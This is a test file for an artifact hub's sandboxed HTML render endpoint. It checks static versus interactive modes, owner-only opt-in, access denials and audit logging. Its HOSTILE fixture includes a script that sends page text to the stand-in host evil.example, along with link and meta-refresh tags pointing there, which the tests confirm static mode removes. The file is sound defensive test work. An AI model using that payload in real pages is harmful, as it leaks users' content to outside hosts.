// Slice 4b: the sandbox render endpoint, the owner's interactive opt-in, and the item JSON
// the web app reads. Security properties 1, 2, 3 and 6 of the slice brief live here.

import { createAgentToken, revokeAgentToken } from "@artifact-hub/core";
import { describe, expect, it, vi } from "vitest";
import * as renderer from "../src/render-html.js";
import {
  agentFor,
  email,
  type Hub,
  json,
  makeHub,
  multipart,
  PDF_BYTES,
  session,
  useTestDatabase,
} from "./helpers.js";

const t = useTestDatabase();

// biome-ignore lint/suspicious/noExplicitAny: response bodies are JSON read back from the wire
type Json = Record<string, any>;

const NOT_FOUND = { error: { code: "not_found", message: "not found" } };
const RANDOM_ITEM = "itm_0190a1b2-c3d4-7e5f-8a9b-0c1d2e3f4a5b";

/** Every channel static mode must remove: scripts, link hints, meta refresh. */
const HOSTILE = [
  "<h1>Quarterly numbers</h1>",
  "<script>fetch('https://evil.example/?c='+document.body.innerText)</script>",
  '<link rel="preconnect" href="https://evil.example">',
  '<link rel="stylesheet" href="https://evil.example/s.css">',
  '<meta http-equiv="refresh" content="0;url=https://evil.example/">',
  '<META HTTP-EQUIV="Refresh" CONTENT="1">',
  '<p onclick="alert(1)">numbers</p>',
].join("");

async function publish(
  hub: Hub,
  headers: Record<string, string>,
  html: string,
  dataClass?: "working" | "confidential",
): Promise<{ item: Json; version: Json }> {
  const res = await hub.app.request(
    "/api/items",
    json(
      "POST",
      { kind: "html", title: "Page", html, ...(dataClass ? { data_class: dataClass } : {}) },
      headers,
    ),
  );
  if (res.status !== 201) throw new Error(`publish failed: ${res.status} ${await res.text()}`);
  return (await res.json()) as never;
}

const render = (hub: Hub, itemId: string, versionId: string, headers: Record<string, string>) => {
  const prefix = "X-Dev-Agent" in headers ? "/api/cli" : "/api";
  return hub.app.request(`${prefix}/items/${itemId}/versions/${versionId}/render`, { headers });
};

async function renderOk(hub: Hub, itemId: string, versionId: string, headers: Record<string, string>) {
  const res = await render(hub, itemId, versionId, headers);
  expect(res.status, await res.clone().text()).toBe(200);
  return (await res.json()) as Json;
}

const setMode = (hub: Hub, itemId: string, interactive: boolean, headers: Record<string, string>) => {
  const prefix = "X-Dev-Agent" in headers ? "/api/cli" : "/api";
  return hub.app.request(`${prefix}/items/${itemId}/render-mode`, json("PUT", { interactive }, headers));
};

async function audit(itemId: string) {
  return t.handle.sql<
    {
      action: string;
      outcome: string;
      reason: string | null;
      actor_user_id: string | null;
      actor_agent_id: string | null;
      version_id: string | null;
      detail: Record<string, unknown>;
    }[]
  >`SELECT action, outcome, reason, actor_user_id, actor_agent_id, version_id, detail
    FROM audit_events WHERE item_id = ${itemId} ORDER BY at, id`;
}

async function userId(address: string): Promise<string> {
  const [row] = await t.handle.sql<{ id: string }[]>`SELECT id FROM users WHERE email = ${address}`;
  if (!row) throw new Error("no such user");
  return row.id;
}

function expectStatic(body: Json) {
  expect(body.mode).toBe("static");
  expect(body.shim_path).toBe("/__shim/static");
  const html = body.html as string;
  expect(html).not.toMatch(/<script/i);
  expect(html).not.toMatch(/<link/i);
  expect(html).not.toMatch(/http-equiv\s*=\s*["']?refresh/i);
  expect(html).not.toMatch(/onclick/i);
  expect(html).not.toContain("evil.example");
  expect(html).toContain("Quarterly numbers");
}

describe("render: which mode an item gets (C10)", () => {
  it("a confidential item renders static (no script, link or meta refresh) until the owner opts in; working renders interactive", async () => {
    const hub = makeHub(t.db);
    const owner = email("owner");
    const conf = await publish(hub, session(owner), HOSTILE, "confidential");
    const body = await renderOk(hub, conf.item.id, conf.version.id, session(owner));
    expectStatic(body);
    expect(body.report.scripts).toBeGreaterThanOrEqual(1);
    expect(body.report.links).toBe(2);
    expect(body.report.metaHttpEquiv).toBe(2);
    expect(body).toMatchObject({
      item_id: conf.item.id,
      version_id: conf.version.id,
      content_origin: `https://i${conf.item.id.toLowerCase()}.hubcontent.test`,
    });

    expect((await setMode(hub, conf.item.id, true, session(owner))).status).toBe(200);
    const opted = await renderOk(hub, conf.item.id, "current", session(owner));
    expect(opted.mode).toBe("interactive");
    expect(opted.shim_path).toBe("/__shim/interactive");

    expect((await setMode(hub, conf.item.id, false, session(owner))).status).toBe(200);
    expectStatic(await renderOk(hub, conf.item.id, "current", session(owner)));

    const working = await publish(hub, session(owner), HOSTILE);
    const w = await renderOk(hub, working.item.id, "current", session(owner));
    expect(w.mode).toBe("interactive");
    expect(w.html).toContain("evil.example"); // interactive hands the page over as written
  });

  it("the opt-in has no effect on a customer-class item", async () => {
    const hub = makeHub(t.db);
    const owner = email("owner");
    // The API refuses to create customer items, so the row is changed directly.
    const pub = await publish(hub, session(owner), HOSTILE, "confidential");
    await t.handle
      .sql`UPDATE items SET data_class = 'customer', html_interactive = true WHERE id = ${pub.item.id}`;
    expectStatic(await renderOk(hub, pub.item.id, "current", session(owner)));
    const item = (
      (await (await hub.app.request(`/api/items/${pub.item.id}`, { headers: session(owner) })).json()) as Json
    ).item as Json;
    expect(item.render).toEqual({ mode: "static", interactive_opt_in: true, can_opt_in: false });
    // And it cannot be turned on through the API.
    await t.handle.sql`UPDATE items SET html_interactive = false WHERE id = ${pub.item.id}`;
    const res = await setMode(hub, pub.item.id, true, session(owner));
    expect(res.status).toBe(400);
    expect(await res.json()).toEqual({
      error: { code: "invalid", message: "customer items always render in static mode" },
    });
    expectStatic(await renderOk(hub, pub.item.id, "current", session(owner)));
  });
});

describe("render-mode: only the owner in person", () => {
  it("an editor (403), a stranger (404) and the owner's own agent with share (403) are refused; nothing changes; each denial is audited", async () => {
    const hub = makeHub(t.db);
    const owner = email("owner");
    const editor = email("editor");
    const stranger = email("stranger");
    const pub = await publish(hub, session(owner), HOSTILE, "confidential");
    const id = pub.item.id as string;
    const share = await hub.app.request(
      `/api/items/${id}/share`,
      json("POST", { people: [{ email: editor, role: "editor" }] }, session(owner)),
    );
    expect(share.status).toBe(200);
    await hub.app.request("/api/me", { headers: session(stranger) });
    const agent = await agentFor(hub, owner, ["read", "publish", "share"]);

    const byEditor = await setMode(hub, id, true, session(editor));
    expect(byEditor.status).toBe(403);
    const byStranger = await setMode(hub, id, true, session(stranger));
    expect(byStranger.status).toBe(404);
    expect(await byStranger.json()).toEqual(NOT_FOUND);
    const byAgent = await setMode(hub, id, true, agent.headers);
    expect(byAgent.status).toBe(403);
    expect(((await byAgent.json()) as Json).error.code).toBe("forbidden");

    const [row] = await t.handle.sql<
      { html_interactive: boolean }[]
    >`SELECT html_interactive FROM items WHERE id = ${id}`;
    expect(row?.html_interactive).toBe(false);
    expectStatic(await renderOk(hub, id, "current", session(owner)));

    const denials = (await audit(id)).filter((r) => r.action === "item.render_mode");
    expect(denials.map((r) => [r.outcome, r.reason, r.actor_user_id, r.actor_agent_id])).toEqual([
      ["denied", "not_owner", await userId(editor), null],
      ["denied", "no_access", await userId(stranger), null],
      ["denied", "owner_in_person_only", await userId(owner), agent.agent_id],
    ]);
  });

  it("the owner's change returns the new render state and is audited with before, after and dataClass", async () => {
    const hub = makeHub(t.db);
    const owner = email("owner");
    const pub = await publish(hub, session(owner), "<p>x</p>", "confidential");
    const res = await setMode(hub, pub.item.id, true, session(owner));
    expect(res.status).toBe(200);
    expect(await res.json()).toEqual({
      item_id: pub.item.id,
      before: { interactive_opt_in: false },
      after: { interactive_opt_in: true },
      render: { mode: "interactive", interactive_opt_in: true, can_opt_in: true },
    });
    const rows = (await audit(pub.item.id)).filter((r) => r.action === "item.render_mode");
    expect(rows).toEqual([
      expect.objectContaining({
        outcome: "allowed",
        actor_user_id: await userId(owner),
        detail: { before: false, after: true, dataClass: "confidential" },
      }),
    ]);
  });

  it("rejects a malformed body and non-html items", async () => {
    const hub = makeHub(t.db);
    const owner = email("owner");
    const pub = await publish(hub, session(owner), "<p>x</p>", "confidential");
    for (const body of [{}, { interactive: "yes" }, { interactive: true, extra: 1 }]) {
      const res = await hub.app.request(
        `/api/items/${pub.item.id}/render-mode`,
        json("PUT", body, session(owner)),
      );
      expect(res.status, JSON.stringify(body)).toBe(400);
    }
    const pdf = (await (
      await hub.app.request(
        "/api/items",
        multipart(
          { kind: "pdf", title: "R", file: new Blob([PDF_BYTES as Uint8Array<ArrayBuffer>]) },
          session(owner),
        ),
      )
    ).json()) as Json;
    expect((await setMode(hub, pdf.item.id, true, session(owner))).status).toBe(400);
  });
});

describe("render: access and audit", () => {
  it("a person without access gets the standard 404 (same body as a random id) and no allowed item.open row", async () => {
    const hub = makeHub(t.db);
    const owner = email("owner");
    const stranger = email("stranger");
    const pub = await publish(hub, session(owner), "<p>secret</p>", "confidential");
    const res = await render(hub, pub.item.id, pub.version.id, session(stranger));
    expect(res.status).toBe(404);
    const random = await render(hub, RANDOM_ITEM, "current", session(stranger));
    expect(random.status).toBe(404);
    expect(await res.json()).toEqual(await random.json());

    const opens = (await audit(pub.item.id)).filter((r) => r.action === "item.open");
    expect(opens.filter((r) => r.outcome === "allowed")).toEqual([]);
    // The refusal itself is recorded, as on the content route.
    expect(opens.map((r) => [r.outcome, r.reason, r.actor_user_id])).toEqual([
      ["denied", "no_access", await userId(stranger)],
    ]);
  });

  it("writes exactly one allowed item.open row per render, with the version id and the mode", async () => {
    const hub = makeHub(t.db);
    const owner = email("owner");
    const pub = await publish(hub, session(owner), "<p>one</p>", "confidential");
    await renderOk(hub, pub.item.id, pub.version.id, session(owner));
    await renderOk(hub, pub.item.id, "current", session(owner));
    const opens = (await audit(pub.item.id)).filter((r) => r.action === "item.open");
    expect(opens.map((r) => [r.outcome, r.version_id, r.detail.mode])).toEqual([
      ["allowed", pub.version.id, "static"],
      ["allowed", pub.version.id, "static"],
    ]);
  });

  it("restore then render shows the restored bytes", async () => {
    const hub = makeHub(t.db);
    const owner = email("owner");
    const pub = await publish(hub, session(owner), "<p>first text</p>");
    const v2 = await hub.app.request(
      `/api/items/${pub.item.id}/versions`,
      json("POST", { kind: "html", html: "<p>second text</p>" }, session(owner)),
    );
    expect(v2.status).toBe(201);
    expect((await renderOk(hub, pub.item.id, "current", session(owner))).html).toContain("second text");
    const restored = await hub.app.request(
      `/api/items/${pub.item.id}/restore`,
      json("POST", { version_id: pub.version.id }, session(owner)),
    );
    expect(restored.status).toBe(201);
    const v3 = ((await restored.json()) as Json).version;
    const after = await renderOk(hub, pub.item.id, "current", session(owner));
    expect(after.version_id).toBe(v3.id);
    expect(after.html).toContain("first text");
    expect(after.html).not.toContain("second text");
  });

  it("discards interactive output when the owner turns it off during the read", async () => {
    const hub = makeHub(t.db);
    const owner = session(email("mode-change"));
    const pub = await publish(hub, owner, "<p>Private text</p>", "confidential");
    expect((await setMode(hub, pub.item.id, true, owner)).status).toBe(200);
    const read = hub.blobs.get.bind(hub.blobs);
    hub.blobs.get = async (ref) => {
      const bytes = await read(ref);
      hub.blobs.get = read;
      expect((await setMode(hub, pub.item.id, false, owner)).status).toBe(200);
      return bytes;
    };
    const res = await render(hub, pub.item.id, "current", owner);
    expect(res.status).toBe(409);
    expect(await res.text()).not.toContain("Private text");
    const opens = (await audit(pub.item.id)).filter((r) => r.action === "item.open");
    expect(opens.map((r) => [r.outcome, r.reason])).toEqual([["denied", "render_changed"]]);
  });

  it("withholds the prepared document if the agent token is revoked during the read", async () => {
    const hub = makeHub(t.db, { FEATURE_AGENT_TOKENS: "1" });
    const owner = email("render-token");
    const pub = await publish(hub, session(owner), "<p>Private text</p>");
    const user = { kind: "user" as const, userId: await userId(owner) };
    const token = await createAgentToken(t.db, user, {
      name: "render-reader",
      kind: "delegated",
      scopes: ["read"],
      resource: "cli",
    });
    const read = hub.blobs.get.bind(hub.blobs);
    hub.blobs.get = async (ref) => {
      const bytes = await read(ref);
      hub.blobs.get = read;
      await revokeAgentToken(t.db, user, token.tokenId);
      return bytes;
    };
    const res = await hub.app.request(`/api/cli/items/${pub.item.id}/versions/current/render`, {
      headers: { Authorization: `Bearer ${token.rawToken}` },
    });
    expect(res.status).toBe(403);
    expect(await res.text()).not.toContain("Private text");
    const opens = (await audit(pub.item.id)).filter((r) => r.action === "item.open");
    expect(opens.map((r) => [r.outcome, r.reason])).toEqual([["denied", "token_revoked"]]);
  });

  it("returns retryable 503 and audits temporary preview failures separately from static refusal", async () => {
    const log = { warn: vi.fn(), error: vi.fn() };
    const hub = makeHub(t.db, {}, { log });
    const owner = session(email("busy-reader"));
    for (const dataClass of ["confidential", "working"] as const) {
      const pub = await publish(hub, owner, "<p>Private text</p>", dataClass);
      const fail = vi
        .spyOn(renderer, "prepareHubHtml")
        .mockRejectedValueOnce(new renderer.HtmlRenderError("busy"));
      log.warn.mockClear();
      try {
        const res = await render(hub, pub.item.id, "current", owner);
        expect(res.status).toBe(503);
        expect(res.headers.get("retry-after")).toBe("5");
        expect(res.headers.get("cache-control")).toBe("no-store");
        expect(await res.json()).toEqual({
          error: {
            code: "unavailable",
            message: "HTML preview temporarily unavailable. Try again in a moment.",
          },
        });
        expect(log.warn.mock.calls).toEqual([["hub: HTML preview unavailable (busy)"]]);
        expect(log.error).not.toHaveBeenCalled();
        const opens = (await audit(pub.item.id)).filter((r) => r.action === "item.open");
        expect(opens.map((r) => [r.outcome, r.reason])).toEqual([["denied", "render_unavailable"]]);
      } finally {
        fail.mockRestore();
      }
      await renderOk(hub, pub.item.id, "current", owner);
    }
  });

  it("a document static mode refuses gets 422, a denied item.open row and no allowed one", async () => {
    const hub = makeHub(t.db);
    const owner = email("owner");
    const pub = await publish(hub, session(owner), "<plaintext>x", "confidential");
    const res = await render(hub, pub.item.id, "current", session(owner));
    expect(res.status).toBe(422);
    expect(res.headers.has("retry-after")).toBe(false);
    expect(await res.json()).toEqual({
      error: { code: "cannot_render_static", message: "this artifact cannot be displayed in static mode" },
    });
    const opens = (await audit(pub.item.id)).filter((r) => r.action === "item.open");
    expect(opens.map((r) => [r.outcome, r.reason, r.version_id])).toEqual([
      ["denied", "cannot_render_static", pub.version.id],
    ]);
  });

  it("only html renders (400); the response is no-store; the raw content route is unchanged (text/plain)", async () => {
    const hub = makeHub(t.db);
    const owner = email("owner");
    const pdf = (await (
      await hub.app.request(
        "/api/items",
        multipart(
          { kind: "pdf", title: "R", file: new Blob([PDF_BYTES as Uint8Array<ArrayBuffer>]) },
          session(owner),
        ),
      )
    ).json()) as Json;
    const res = await render(hub, pdf.item.id, "current", session(owner));
    expect(res.status).toBe(400);
    expect(await res.json()).toEqual({
      error: { code: "invalid", message: "only html items are rendered in the sandbox" },
    });
    expect((await audit(pdf.item.id)).filter((r) => r.action === "item.open")).toEqual([]);

    const pub = await publish(hub, session(owner), "<p>x</p>");
    const ok = await render(hub, pub.item.id, "current", session(owner));
    expect(ok.headers.get("cache-control")).toBe("no-store");
    expect(ok.headers.get("content-type")).toMatch(/^application\/json/);
    const raw = await hub.app.request(`/api/items/${pub.item.id}/versions/${pub.version.id}/content`, {
      headers: session(owner),
    });
    expect(raw.headers.get("content-type")).toBe("text/plain; charset=utf-8");
    expect(raw.headers.get("content-security-policy")).toBe("sandbox; default-src 'none'");
  });

  it("an agent token that can read the item can render it, and the row records the agent", async () => {
    const hub = makeHub(t.db);
    const owner = email("owner");
    const { headers: agentHeaders, agent_id } = await agentFor(hub, owner, ["read"]);
    const pub = await publish(hub, session(owner), "<p>x</p>", "confidential");
    expect((await renderOk(hub, pub.item.id, "current", agentHeaders)).mode).toBe("static");
    const opens = (await audit(pub.item.id)).filter((r) => r.action === "item.open");
    expect(opens.map((r) => [r.outcome, r.actor_agent_id])).toEqual([["allowed", agent_id]]);
  });
});

describe("item, version and audit JSON for the web app", () => {
  it("items carry owner, current version number, updated_at and (html) render; versions carry author and agent", async () => {
    const hub = makeHub(t.db);
    const owner = email("owner");
    const viewer = email("viewer");
    const agent = await agentFor(hub, owner, ["read", "publish"]);
    const pub = await publish(hub, session(owner), "<p>x</p>", "confidential");
    const id = pub.item.id as string;
    expect(pub.item).toMatchObject({
      owner: { email: owner, name: owner.split("@")[0] },
      current_version_number: 1,
      render: { mode: "static", interactive_opt_in: false, can_opt_in: true },
    });
    expect(pub.item.updated_at).toBe(pub.version.created_at);

    const v2 = await hub.app.request(
      `/api/cli/items/${id}/versions`,
      json("POST", { kind: "html", html: "<p>y</p>" }, agent.headers),
    );
    expect(v2.status).toBe(201);
    const got = (
      (await (await hub.app.request(`/api/items/${id}`, { headers: session(owner) })).json()) as Json
    ).item;
    expect(got.current_version_number).toBe(2);
    // Existing fields are still there, unchanged.
    expect(Object.keys(got)).toEqual(
      expect.arrayContaining([
        "id",
        "kind",
        "title",
        "owner_user_id",
        "data_class",
        "link",
        "current_version_id",
        "created_at",
        "role",
        "url",
      ]),
    );

    const versions = (
      (await (await hub.app.request(`/api/items/${id}/versions`, { headers: session(owner) })).json()) as Json
    ).versions as Json[];
    expect(versions.map((v) => [v.number, v.author.email, v.agent])).toEqual([
      [1, owner, null],
      [2, owner, { id: agent.agent_id, name: "CLI via Cloudflare Access" }],
    ]);

    // Another person sees can_opt_in false; the agent too (it is never the owner).
    await hub.app.request(
      `/api/items/${id}/share`,
      json("POST", { people: [{ email: viewer, role: "viewer" }] }, session(owner)),
    );
    const asViewer = (
      (await (await hub.app.request(`/api/items/${id}`, { headers: session(viewer) })).json()) as Json
    ).item;
    expect(asViewer.render.can_opt_in).toBe(false);
    const asAgent = (
      (await (await hub.app.request(`/api/cli/items/${id}`, { headers: agent.headers })).json()) as Json
    ).item;
    expect(asAgent.render.can_opt_in).toBe(false);

    const events = (
      (await (await hub.app.request(`/api/items/${id}/audit`, { headers: session(owner) })).json()) as Json
    ).events as Json[];
    const created = events.find((e) => e.action === "version.create") as Json;
    expect(created.actor).toEqual({ email: owner, name: owner.split("@")[0] });
    expect(created.agent).toEqual({ id: agent.agent_id, name: "CLI via Cloudflare Access" });
    const publishEvent = events.find((e) => e.action === "item.publish") as Json;
    expect(publishEvent.agent).toBeNull();
  });

  it("non-html items have no render field", async () => {
    const hub = makeHub(t.db);
    const owner = email("owner");
    const pdf = (await (
      await hub.app.request(
        "/api/items",
        multipart(
          { kind: "pdf", title: "R", file: new Blob([PDF_BYTES as Uint8Array<ArrayBuffer>]) },
          session(owner),
        ),
      )
    ).json()) as Json;
    expect(pdf.item).not.toHaveProperty("render");
    expect(pdf.item.current_version_number).toBe(1);
  });
});
